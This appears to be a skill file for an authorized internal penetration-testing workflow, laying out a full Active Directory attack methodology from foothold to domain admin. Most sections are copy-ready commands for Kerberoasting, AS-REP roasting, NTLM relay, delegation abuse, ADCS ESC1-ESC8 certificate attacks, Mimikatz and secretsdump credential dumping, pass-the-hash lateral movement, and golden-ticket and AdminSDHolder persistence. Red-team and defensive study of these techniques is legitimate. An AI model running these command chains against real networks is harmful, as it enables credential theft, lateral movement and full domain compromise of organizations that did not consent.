---
name: ad-windows-internal-battery
description: >-
  Full Active Directory / Windows internal battery: enumeration, Kerberoasting, AS-REP roasting, NTLM relay, delegation abuse, ADCS (ESC1-ESC8), credential dumping, lateral movement, persistence, and domain dominance chains. For post-foothold internal engagements after P4 RCE or VPN/foothold access.
tags:
  - ad
  - active-directory
  - windows
  - internal
  - kerberoasting
  - ntlm-relay
  - adcs
  - methodology
---

# 🏰 AD/WINDOWS INTERNAL BATTERY (Domain Dominance Methodology)

**Placement:** Run after P4 RCE / VPN / internal foothold. Requires: valid domain account (even low-priv), network reachability to DCs, or compromised domain-joined host.

**Safety:** All dumps are credential material — treat as max-sensitivity. `state/safety_limits.md` applies: no destructive actions, minimal lateral spread, test markers, full evidence capture.

---

## W-0 ENUMERATION (before any attack)

### W-0.1 Domain recon
- **BloodHound / SharpHound** (data collection):
  ```bash
  # From Windows host
  .\SharpHound.exe -c All --zipfilename bh_$(date +%s).zip
  # From Linux
  bloodhound-python -u user -p pass -d domain.local -ns <DC_IP> -c All --zip
  ```
  → Ingest to BloodHound GUI / Neo4j → identify attack paths (this is your P2 for AD).
- **PowerView / net commands**:
  ```powershell
  Get-NetDomain; Get-NetDomainController; Get-NetUser; Get-NetGroup "Domain Admins"
  Get-NetComputer | select dnshostname, operatingsystem
  Find-LocalAdminAccess  # where can we move laterally NOW
  ```
- **From Linux**: enum4linux, ldapsearch, crackmapexec:
  ```bash
  crackmapexec smb <DC> -u user -p pass --users --groups --shares
  enum4linux -a <DC>
  ```

### W-0.2 Situational awareness
- **Domain trust map**: `nltest /domain_trusts`, `Get-NetDomainTrust` — are there other domains to abuse?
- **LAPS**: `Get-NetComputer | ? {$_.ms-Mcs-AdmPwd -ne $null}` — can we read local admin passwords?
- **GPP passwords**: check SYSVOL for `cpassword` in Group Policy Preferences (decryptable with known key).
- **Delegation**: `Get-NetComputer -Unconstrained`, `Get-NetUser -TrustedToAuth` — prime targets.
- **Service accounts**: `Get-NetUser -SPN` — all SPN accounts (Kerberoasting targets).

Deliverable: `state/ad_recon.md` — DCs, trusts, privileged groups, SPN accounts, delegation config, BloodHound zip path.

---

## W-1 KERBEROASTING (SPN ticket → offline crack)

### W-1.1 Target selection
- SPN accounts with: weak passwords (human-set), high privileges (service accounts with DA-equivalent), old accounts.
- Prioritize: SQL service accounts, IIS app pools, backup agents.

### W-1.2 Request TGS tickets
```powershell
# PowerView
Get-NetUser -SPN | Get-DomainSPNTicket -Format Hashcat > kerb_tickets.txt
# Or Rubeus
.\Rubeus.exe kerberoast /outfile:kerb_tickets.txt
```
```bash
# From Linux (impacket)
GetUserSPNs.py -request -dc-ip <DC> domain.local/user:pass -outputfile kerb_tickets.txt
```

### W-1.3 Offline crack
```bash
hashcat -m 13100 kerb_tickets.txt /usr/share/wordlists/rockyou.txt -r rules/best64.rule
# Or john
john --format=krb5tgs kerb_tickets.txt --wordlist=rockyou.txt
```

### W-1.4 Success criteria
- Cracked password → lateral movement as that service account.
- Document: account name, SPN, privilege level, cracked password hash (evidence).

---

## W-2 AS-REP ROASTING (no pre-auth required)

### W-2.1 Find vulnerable accounts
```powershell
Get-NetUser -PreauthNotRequired
```
```bash
# Linux
GetNPUsers.py domain.local/ -usersfile users.txt -dc-ip <DC> -outputfile asrep_hashes.txt
```

### W-2.2 Request AS-REP & crack
```bash
hashcat -m 18200 asrep_hashes.txt rockyou.txt
```

### W-2.3 Common targets
- Service accounts with "Do not require Kerberos preauthentication" enabled (legacy compatibility).

---

## W-3 NTLM RELAY (man-in-the-middle → lateral movement)

### W-3.1 SMB relay (to another host)
```bash
# Responder (poison LLMNR/NBT-NS/mDNS)
responder -I eth0 -rdw
# Or mitm6 (IPv6)
mitm6 -d domain.local

# Relay captured auth to target
ntlmrelayx.py -t <TARGET_IP> -smb2support --no-http-server
```

### W-3.2 LDAP relay (if LDAP signing not enforced)
```bash
ntlmrelayx.py -t ldap://<DC> --escalate-user <lowpriv_user>
# Creates computer account → Resource-Based Constrained Delegation → escalate
```

### W-3.3 HTTP/ADCS relay (prize target)
```bash
ntlmrelayx.py -t http://<ADCS_SERVER>/certsrv/certfnsh.asp --adcs --template User
# Gets certificate → authenticate as any user for 1 year (no password needed)
```

### W-3.4 Success criteria
- Shell on target host, or
- Certificate obtained (ADCS), or
- Elevated privileges via relay.

---

## W-4 DELEGATION ABUSE

### W-4.1 Unconstrained Delegation (print spooler coercion → TGT theft)
```bash
# Find unconstrained delegation hosts
Get-NetComputer -Unconstrained
# If you own one, coerce DC to authenticate to it
printerbug.py domain.local/user:pass@<DC> <YOUR_HOST>
# Wait → capture TGT in memory → reuse
```

### W-4.2 Constrained Delegation (protocol transition abuse)
- Service accounts with `TrustedToAuthForDelegation` → request TGS as ANY user → impersonate domain admin.
```bash
# Via S4U2Self + S4U2Proxy
Rubeus.exe s4u /user:svc_account /rc4:<hash> /impersonateuser:Administrator /msdsspn:cifs/dc.domain.local
```

### W-4.3 Resource-Based Constrained Delegation (RBCD)
- If you can write `msDS-AllowedToActOnBehalfOfOtherIdentity` on a computer object:
  ```powershell
  Set-ADComputer -Identity TARGET -PrincipalsAllowedToDelegateToAccount <YOUR_COMPUTER>
  # Then request TGS impersonating any user
  Rubeus.exe s4u /user:YOUR_COMPUTER /impersonateuser:Administrator /msdsspn:host/target.domain.local
  ```

---

## W-5 AD CS (Active Directory Certificate Services) — ESC1..ESC8

**The highest-yield modern AD attack vector.**

### W-5.1 Enumerate ADCS
```bash
# Certify (recommended tool)
certify.exe find
certify.exe find /vulnerable
# Or
./Certify.exe cas
./Certify.exe find /enrollmentagent
```

### W-5.2 ESC1 — Enrollee supplies subject (template allows SAN)
- Template allows requestor to specify Subject Alternative Name:
  ```bash
  certify.exe request /ca:"CA-NAME\CA-INSTANCE" /template:"VulnerableTemplate" /altname:"administrator"
  # → certificate as administrator → authenticate
  certify.exe certauth /pfx:"cert.pfx" /password:"pass"
  # → get TGT or use with PKINIT
  ```

### W-5.3 ESC2 — Any purpose EKU / no EKU
- Certificate can be used for ANY purpose (including client auth):
  ```bash
  # Request cert from template with "AnyPurpose" EKU
  certify.exe request /ca:... /template:AnyPurposeTemplate /altname:administrator
  ```

### W-5.4 ESC3 — Enrollment agent
- Template allows enrollment agent → request cert ON BEHALF of another user:
  ```bash
  # Step 1: get enrollment agent cert
  certify.exe request /ca:... /template:EnrollmentAgentTemplate
  # Step 2: use it to request cert for Domain Admin
  certify.exe request /ca:... /template:UserTemplate /onbehalfof:"DOMAIN\Administrator" /enrollcert:"agent.pfx"
  ```

### W-5.5 ESC4 — Vulnerable ACLs on template
- If you have write access to template object → modify to allow ESC1/2/3.

### W-5.6 ESC5 — Vulnerable ACLs on CA object
- Write access to CA → enable/disable templates, or add yourself as officer.

### W-5.7 ESC6 — EDITF_ATTRIBUTESUBJECTALTNAME2 on CA
- CA has flag that allows SAN in cert request regardless of template (like ESC1 but at CA level):
  ```bash
  # Detect: check CA registry for EditFAttributesubjectaltname2
  # If enabled → request any SAN on ANY template
  ```

### W-5.8 ESC7 — ManageCA / ManageCertificates rights
- You have CA management rights → issue certs, modify templates, or approve denied requests.

### W-5.9 ESC8 — NTLM relay to HTTP enrollment endpoint (see W-3.3)
- Relay captured NTLM creds to `http://<CA>/certsrv/certfnsh.asp` → get cert as that user → 1-year auth without password.

### W-5.10 Success criteria
- Certificate obtained as Domain Admin or equivalent.
- Store cert (`.pfx`) securely, document sha256.

---

## W-6 CREDENTIAL DUMPING (post-admin access)

### W-6.1 Local SAM (Windows host)
```bash
# From admin shell
secretsdump.py domain.local/Administrator:pass@<HOST> -sam
```

### W-6.2 LSASS (in-memory creds)
```powershell
# Mimikatz
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" "exit"
```
```bash
# Pypykatz from Linux (via SMB)
pypykatz lsa minidump <HOST> -u Administrator -p pass -d domain.local
```

### W-6.3 NTDS.dit (Domain Controller — the crown jewels)
```bash
# From DA shell on DC or with DA creds remotely
ntdsutil "ac i ntds" "ifm" "create full c:\temp\ntds" q q
# Then extract NTDS.dit + SYSTEM hive → offline crack
secretsdump.py -ntds ntds.dit -system SYSTEM LOCAL
# Or remote
secretsdump.py domain.local/Administrator:pass@<DC> -just-dc
```

### W-6.4 DPAPI (credentials, cookies, SSH keys, wifi passwords)
```powershell
# mimikatz DPAPI masterkey extraction
.\mimikatz.exe "sekurlsa::dpapi" exit
# Then decrypt user-specific blobs
```

### W-6.5 Evidence standard
- Dump to local file, hash immediately, note count of creds (never enumerate full list to customer).
- For NTDS: count entries, sample 2-3 hashes as proof.

---

## W-7 LATERAL MOVEMENT

### W-7.1 Pass-the-Hash / Pass-the-Ticket
```bash
# SMB
crackmapexec smb <TARGET> -u admin -H <NTLM_HASH> -x "whoami"
# WinRM
evil-winrm -i <TARGET> -u admin -H <NTLM_HASH>
# RDP (if hash works)
xfreerdp /u:admin /pth:<NTLM_HASH> /v:<TARGET>
```

### W-7.2 PsExec / WMI / WinRM / DCOM
```bash
# Impacket suite
psexec.py domain.local/admin:pass@<TARGET>
wmiexec.py domain.local/admin:pass@<TARGET>
```

### W-7.3 Remote Services (SSH, RDP, WinRM)
- Direct login with dumped creds (fastest, stealthiest).

### W-7.4 Delegation-based (see W-4)
- S4U2Self/Proxy → impersonate admin on target.

### W-7.5 Evidence
- Screenshot/evidence of shell on new host + hostname in prompt.
- Count lateral steps for chain documentation.

---

## W-8 PERSISTENCE (minimal, for proof only)

### W-8.1 Golden Ticket (long-term DA access)
```powershell
# After krbtgt hash dump
.\mimikatz.exe "kerberos::golden /domain:domain.local /sid:S-1-5-21-... /krbtgt:<hash> /user:Administrator /id:500 /ptt" exit
```
**Proof:** show you can access resource as DA without password. **Do NOT** leave the ticket in memory — document, then purge.

### W-8.2 Silver Ticket (service account persistence)
- Forge TGS for specific service with stolen service account hash.

### W-8.3 AdminSDHolder / SDProp backdoor
- Modify ACLs on `CN=AdminSDHolder,CN=System,DC=...` → recurse to all protected groups.

### W-8.4 Evidence
- Proof of access restoration (e.g., access share again with golden ticket).
- Immediately revoke after proof (purge ticket, revert ACL).

---

## W-9 DOMAIN DOMINANCE CHAIN (typical full path)

1. Foothold: VPN or low-priv domain account.
2. BloodHound → attack path identified.
3. Kerberoasting → crack service account (medium priv).
4. NTLM relay to ADCS → ESC8 → certificate as DA.
5. OR: Unconstrained delegation → coerce DC → dump memory → krbtgt hash.
6. Domain Admin → NTDS.dit dump → full domain credentials.
7. Persistence proof → golden ticket → revoke after proof.

EOF marker for report: `[Foothold] allowed [attacker] to [achieve Domain Admin via ESC8 + NTDS dump], resulting in [complete domain compromise].`

---

## 📋 DELIVERABLES (per AD engagement)

1. `state/ad_recon.md` — DCs, trusts, users, groups, SPNs, delegations.
2. `chain/AD_CHAIN-01.md` — full path from foothold to DA (with evidence links).
3. Findings (per technique):
   - `[Kerberoasting on SQL service account] allows [any authenticated user] to [request and crack TGS ticket], resulting in [service account compromise → lateral movement].`
   - `[ADCS ESC8 via NTLM relay] allows [any authenticated user] to [obtain certificate as any user], resulting in [1-year DA access without password].`
4. Evidence: BloodHound zip, cracked hashes (sample), shell screenshots, NTDS entry counts, golden ticket proof then revocation.

---

## ⚠️ SAFETY & OPSEC (MANDATORY)

- **Noise level**: AD attacks are LOUD. Limit to: 1 coercion attempt, 1-2 relay targets, careful LSASS access.
- **Detection**: expect SOC alerts. Have "justification" ready (engagement approval).
- **Cleanup**: remove dropped tools, purge Kerberos tickets, revert ACL changes, delete uploaded binaries.
- **Data handling**: NTDS.dit / krbtgt hash = max sensitivity. Encrypt at rest, delete after evidence captured.

---

## 🔗 INTEGRATION

- **P4 (RCE)**: if you got shell on domain-joined host → run W-0 enumeration immediately.
- **P5 (Chain)**: AD chain becomes `chain/AD_CHAIN-01.md` → often THE company-ending scenario.
- **Bible-17 (BFLA)**: AD = ultimate BFLA (low-priv → DA via misconfig).
- **Bible-26 (Exposed Credential)**: NTDS dump = maximum credential exposure.
- **Bible-27 (IAM/Confused Deputy)**: AD delegation = confused deputy canon example.

> **Mantra:** AD is won in recon, not exploitation. BloodHound shows you the crown jewels — pick one path, execute cleanly, prove domain dominance, clean up.
